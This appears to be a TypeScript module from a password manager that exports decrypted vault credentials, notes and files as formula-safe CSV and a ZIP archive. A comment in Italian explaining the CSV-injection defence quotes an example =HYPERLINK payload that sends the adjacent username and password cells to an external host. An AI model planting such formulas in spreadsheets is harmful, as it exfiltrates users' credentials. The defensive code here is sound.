/**
 * Vault export — runs entirely client-side.
 *
 * SECURITY: the output is PLAINTEXT. Everything here decrypts data that is
 * otherwise zero-knowledge, so callers MUST gate it behind a master-password
 * re-authentication and warn the user. Nothing is ever sent to the server.
 *
 * Formats are deliberately boring/portable:
 * - CSV with KeePass-style headers (Group,Title,Username,Password,URL,Notes,TOTP),
 *   which KeePass/Bitwarden/Passbolt and this app's own importer all read.
 * - ZIP: mirrors the vault tree — every folder is present (even empty ones), each
 *   folder carries its own credenziali.csv, notes/files sit in their folder, and
 *   credenziali-tutte.csv at the root holds everything for a one-shot import
 *   into another manager.
 */
import type { ItemMeta, VaultItem } from "../api/types";
import { noteDownloadName } from "./files";

/** Caratteri con cui Excel e LibreOffice riconoscono l'inizio di una formula.
 * Le virgolette del CSV non proteggono: vengono tolte in fase di parsing, e
 * quello che resta viene valutato. */
const FORMULA_START = /^[=+\-@\t\r]/;

/**
 * Un campo CSV, con le virgolette raddoppiate e le formule disinnescate.
 *
 * Il titolo di una credenziale lo scrive un collega. `=HYPERLINK("https://
 * esterno/"&B2&C2;"Apri")` in quel campo diventa, per chi apre l'export in
 * Excel, un link a un clic dall'esfiltrazione di username e password della riga
 * accanto; `=WEBSERVICE()` non aspetta nemmeno il clic. L'apice iniziale è la
 * contromisura standard: Excel lo interpreta come "questa cella è testo" e non
 * lo mostra.
 *
 * COSTO, dichiarato perché è reale: l'apice finisce nei byte del file, quindi un
 * valore che comincia davvero per `=`, `+`, `-` o `@` — una password generata
 * può cominciare per `-` — viene riletto con un apice davanti da chi importa il
 * CSV altrove. Il file resta corretto per chi lo legge; è l'import macchina a
 * macchina a perdere il carattere. Fra un export mangiato in casi rari e una
 * formula che parte da sola sul PC di chi esporta, la scelta è questa. Chi
 * migra verso un altro gestore e trova un apice di troppo lo toglie a mano.
 */
export function csvField(v: string | undefined): string {
  const raw = v ?? "";
  const safe = FORMULA_START.test(raw) ? `'${raw}` : raw;
  return `"${safe.replace(/"/g, '""')}"`;
}

/** Folder path segments of an item (excluding the item itself). */
export function itemFolderPath(
  item: VaultItem,
  items: VaultItem[],
  metas: Record<number, ItemMeta>
): string[] {
  const parts: string[] = [];
  const seen = new Set<number>();
  let cur: VaultItem | undefined = item;
  while (cur && cur.parent_id != null && !seen.has(cur.parent_id)) {
    seen.add(cur.parent_id);
    const parent: VaultItem | undefined = items.find((i) => i.id === cur!.parent_id);
    if (!parent) break;
    parts.unshift(metas[parent.id]?.title ?? "?");
    cur = parent;
  }
  return parts;
}

/**
 * Deepest folder path shared by all the given root items' parents. Exports are
 * written relative to it, so exporting a few credentials out of
 * "Clienti / ACME" yields them at the archive root instead of rebuilding
 * the whole path from the vault root.
 */
export function commonBasePath(
  rootIds: number[],
  items: VaultItem[],
  metas: Record<number, ItemMeta>
): string[] {
  const paths = rootIds
    .map((id) => items.find((i) => i.id === id))
    .filter((i): i is VaultItem => !!i)
    .map((i) => itemFolderPath(i, items, metas));
  if (!paths.length) return [];
  let base = paths[0];
  for (const p of paths.slice(1)) {
    let k = 0;
    while (k < base.length && k < p.length && base[k] === p[k]) k++;
    base = base.slice(0, k);
  }
  return base;
}

const CSV_HEADER = ["Group", "Title", "Username", "Password", "URL", "Notes", "TOTP"];

/** CSV text for a given set of credential items, paths relative to `base`. */
function csvFor(
  creds: VaultItem[],
  items: VaultItem[],
  metas: Record<number, ItemMeta>,
  base: string[] = []
): string {
  const rows = [CSV_HEADER.map(csvField).join(",")];
  for (const item of creds) {
    const m = metas[item.id];
    if (!m) continue;
    rows.push(
      [
        csvField(itemFolderPath(item, items, metas).slice(base.length).join("/")),
        csvField(m.title),
        csvField(m.username),
        csvField(m.password),
        csvField(m.url),
        csvField(m.notes),
        csvField(m.totp),
      ].join(",")
    );
  }
  // BOM so Excel opens UTF-8 correctly.
  return "﻿" + rows.join("\r\n");
}

const inScope = (id: number, scope?: Set<number>) => !scope || scope.has(id);

/** Every credential we can decrypt (optionally limited to `scope`), as one CSV. */
export function buildCredentialsCsv(
  items: VaultItem[],
  metas: Record<number, ItemMeta>,
  scope?: Set<number>,
  base: string[] = []
): { csv: string; count: number } {
  const creds = items.filter(
    (i) => i.item_type === "credential" && metas[i.id] && inScope(i.id, scope)
  );
  return { csv: csvFor(creds, items, metas, base), count: creds.length };
}

/** A single credential as a one-row CSV (importable anywhere). */
export function buildSingleCredentialCsv(
  item: VaultItem,
  items: VaultItem[],
  metas: Record<number, ItemMeta>
): string {
  return csvFor([item], items, metas);
}

/** Keep ZIP entry names safe and stable across OSes. */
function safeName(name: string): string {
  return (name || "senza-nome").replace(/[\\/:*?"<>|]/g, "_").trim().slice(0, 120) || "senza-nome";
}

function uniquePath(used: Set<string>, path: string): string {
  if (!used.has(path)) {
    used.add(path);
    return path;
  }
  const slash = path.lastIndexOf("/");
  const dir = slash >= 0 ? path.slice(0, slash + 1) : "";
  const file = slash >= 0 ? path.slice(slash + 1) : path;
  const dot = file.lastIndexOf(".");
  const base = dot > 0 ? file.slice(0, dot) : file;
  const ext = dot > 0 ? file.slice(dot) : "";
  let n = 2;
  while (used.has(`${dir}${base} (${n})${ext}`)) n++;
  const out = `${dir}${base} (${n})${ext}`;
  used.add(out);
  return out;
}

/** Safe folder path of an item relative to `base`, as ZIP directory segments. */
function safeDir(
  item: VaultItem,
  items: VaultItem[],
  metas: Record<number, ItemMeta>,
  base: string[] = []
): string {
  return itemFolderPath(item, items, metas).slice(base.length).map(safeName).join("/");
}

/**
 * Full export as a ZIP mirroring the vault tree. `getContent` decrypts a
 * note/file body on demand; failures are skipped so one broken item can't abort
 * the whole export. `scope` limits the export to a set of item ids (already
 * expanded with their descendants by the caller); `base` is the folder path the
 * archive is written relative to (see commonBasePath).
 */
export async function buildVaultZip(
  items: VaultItem[],
  metas: Record<number, ItemMeta>,
  getContent: (item: VaultItem) => Promise<Uint8Array>,
  onProgress?: (line: string) => void,
  scope?: Set<number>,
  base: string[] = []
): Promise<Uint8Array> {
  const files: Record<string, Uint8Array> = {};
  const used = new Set<string>();
  const enc = new TextEncoder();

  // 1. Every folder becomes a directory entry, so the tree matches the vault
  //    even where a folder is empty or holds only credentials.
  for (const folder of items) {
    if (folder.item_type !== "folder" || !metas[folder.id] || !inScope(folder.id, scope)) continue;
    const dir = [safeDir(folder, items, metas, base), safeName(metas[folder.id].title)]
      .filter(Boolean)
      .join("/");
    files[`${dir}/`] = new Uint8Array(0);
  }

  // 2. Credentials: one credenziali.csv inside each folder that has any, plus a
  //    complete credenziali-tutte.csv at the root for importing elsewhere.
  const creds = items.filter(
    (i) => i.item_type === "credential" && metas[i.id] && inScope(i.id, scope)
  );
  const byDir = new Map<string, VaultItem[]>();
  for (const c of creds) {
    const dir = safeDir(c, items, metas, base);
    const list = byDir.get(dir);
    if (list) list.push(c);
    else byDir.set(dir, [c]);
  }
  for (const [dir, list] of byDir) {
    const path = dir ? `${dir}/credenziali.csv` : "credenziali.csv";
    files[path] = enc.encode(csvFor(list, items, metas, base));
    used.add(path);
    onProgress?.(`✓ ${path} (${list.length})`);
  }
  // Only worth a combined file when it isn't just a copy of the single CSV above.
  if (creds.length && byDir.size > 1) {
    files["credenziali-tutte.csv"] = enc.encode(csvFor(creds, items, metas, base));
    used.add("credenziali-tutte.csv");
    onProgress?.(`✓ credenziali-tutte.csv (${creds.length})`);
  }

  // 3. Notes and files, in their folder.
  for (const item of items) {
    if (item.item_type !== "note" && item.item_type !== "file") continue;
    const m = metas[item.id];
    if (!m || !inScope(item.id, scope)) continue;
    const dir = safeDir(item, items, metas, base);
    const baseName = safeName(m.filename || m.title || `item-${item.id}`);
    const name = item.item_type === "note" ? noteDownloadName(baseName) : baseName;
    const path = uniquePath(used, dir ? `${dir}/${name}` : name);
    try {
      files[path] = item.has_content ? await getContent(item) : enc.encode("");
      onProgress?.(`✓ ${path}`);
    } catch {
      onProgress?.(`✗ ${path}: non decifrabile, saltato.`);
    }
  }

  const { zipSync } = await import("fflate");
  return zipSync(files, { level: 6 });
}
